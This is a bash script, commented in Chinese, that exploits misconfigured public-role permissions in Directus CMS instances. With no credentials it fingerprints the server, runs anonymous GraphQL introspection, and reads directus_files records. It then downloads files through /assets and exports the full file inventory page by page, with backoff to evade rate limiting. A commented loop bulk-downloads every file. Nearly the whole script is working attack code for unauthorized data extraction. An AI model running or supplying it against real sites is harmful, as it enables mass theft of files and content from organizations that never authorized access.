#!/usr/bin/env bash
# Directus public 角色越权读取 directus_files + 内容集合，并批量导出文件
# 用法: ./directus_public_files_dump.sh https://cms.example.com [OUTDIR]
# 说明: 零凭据；本机有代理必须 --noproxy '*'，否则结论被代理页/缓存污染
set -u
HOST="${1:?usage: $0 https://cms-host [outdir]}"
OUT="${2:-./directus_dump}"
mkdir -p "$OUT"
CURL=(curl -sS --noproxy '*' --max-time 25 -H 'Content-Type: application/json')

echo "===== [0] 前置：公网可达 + 是不是 Directus ====="
"${CURL[@]}" -o /dev/null -w 'GET /server/info -> %{http_code}\n' "$HOST/server/info"
# 期望 200 {"project_descriptor":"<项目名>","project_name":...}
"${CURL[@]}" "$HOST/server/info"; echo

echo "===== [1] 判据一：/graphql/system 匿名 introspection ====="
"${CURL[@]}" -X POST "$HOST/graphql/system" \
  -d '{"query":"{ __schema { queryType { fields { name } } } }"}' | head -c 1200; echo
# 判据: 200 且 data.__schema.queryType.fields 含 files / files_by_id / files_aggregated
# 反例: {"errors":[{"message":"You don't have permission to access this."}]} → 该实例关掉了系统 GraphQL，跳到 [3] 走 REST

echo "===== [2] 判据二（核心）：public 角色真能读 directus_files 记录行 ====="
"${CURL[@]}" -X POST "$HOST/graphql/system" \
  -d '{"query":"{ files(limit:5, sort:[\"id\"]){ id filename_download type filesize uploaded_on folder width height } }"}'; echo
# 成立: 200 {"data":{"files":[{"id":"<uuid>","filename_download":"...","type":"...","filesize":"..."}]}}
# 不成立: {"data":{"files":[]}}（权限有但库空）或 errors 里 FORBIDDEN / "You don't have permission"
# 总数: {"query":"{ files_aggregated { countAll } }"} / count { id }

echo "===== [3] 判据三：REST 侧交叉复核（Directus 10/11 均可） ====="
"${CURL[@]}" "$HOST/items/directus_files?limit=5&fields=id,filename_download,type,filesize,folder,uploaded_on"; echo
# 判据: 200 {"data":[ ... 真实行 ... ]}

echo "===== [4] 判据四：真下载（/assets/<id> 亦受 directus_files.read 控制） ====="
FID=$("${CURL[@]}" -X POST "$HOST/graphql/system" \
  -d '{"query":"{ files(limit:1){ id filename_download } }"}' \
  | sed -n 's/.*"id":"\([0-9a-f-]\{36\}\)".*/\1/p' | head -n1)
echo "sample file id: ${FID:-<none>}"
if [ -n "${FID:-}" ]; then
  curl -sS --noproxy '*' -D "$OUT/headers.txt" -o "$OUT/sample.bin" \
    "$HOST/assets/$FID?download=1" -w 'GET /assets/<id> -> %{http_code} %{size_download}B\n' || true
  grep -iE '^(HTTP/|content-type|content-disposition|content-length)' "$OUT/headers.txt"
  # 成立: 200 + Content-Disposition: attachment; filename="..."
  # 常见失败: 403 Forbidden（public 只有元数据权限没文件权限）/ 404（id 写错）
fi

echo "===== [5] 内容集合：匿名读页面内容与翻译 ====="
"${CURL[@]}" -X POST "$HOST/graphql" \
  -d '{"query":"{ pages(limit:3){ id status } }"}'; echo
"${CURL[@]}" -X POST "$HOST/graphql" \
  -d '{"query":"{ pages_content(limit:3){ id } }"}'; echo
"${CURL[@]}" -X POST "$HOST/graphql" \
  -d '{"query":"{ pages_translations(limit:3){ id } }"}'; echo

echo "===== [6] 全量清单导出（串行 + 退避，规避 Google Frontend 429） ====="
PAGE=200; OFFSET=0; : > "$OUT/files.jsonl"
while :; do
  RESP=$("${CURL[@]}" -X POST "$HOST/graphql/system" \
    -d "{\"query\":\"{ files(limit:$PAGE, offset:$OFFSET, sort:[\\\"id\\\"]){ id filename_download type filesize folder uploaded_on uploaded_by } }\"}")
  # 429 / rate limited 处理
  if printf '%s' "$RESP" | grep -qiE 'Rate exceeded|429|rate-limit'; then
    echo "[429] offset=$OFFSET 退避 15s 重试"; sleep 15; continue
  fi
  N=$(printf '%s' "$RESP" | grep -o '"id":"[0-9a-f-]\{36\}"' | wc -l | tr -d ' ')
  printf '%s' "$RESP" >> "$OUT/files.raw.jsonl"
  printf '%s' "$RESP" | grep -o '{[^{}]*"filename_download"[^{}]*}' >> "$OUT/files.jsonl"
  echo "offset=$OFFSET got=$N"
  [ "$N" -lt "$PAGE" ] && break
  OFFSET=$((OFFSET+PAGE)); sleep 4     # 关键：串行 + 4s，别并发
done
echo "清单行数: $(wc -l < "$OUT/files.jsonl")  → $OUT/files.jsonl"
# 逐条下载（若要全量落盘）：
# while read -r id; do curl -sS --noproxy '*' -o "$OUT/$id.bin" "$HOST/assets/$id?download=1"; sleep 3; done < ids.txt

echo "===== [7] 假阳性对照 ====="
# 带一个随机无效 token 再打一次，结果应完全相同 → 证明不是残留在前端/网关的 token 生效
curl -sS --noproxy '*' -X POST "$HOST/graphql/system" \
  -H 'Authorization: Bearer zzz.invalid.token' -H 'Content-Type: application/json' \
  -d '{"query":"{ files(limit:1){ id } }"}'; echo
# 另测: 换 UA / 去掉所有头，结果仍一致 = 纯 public 角色权限问题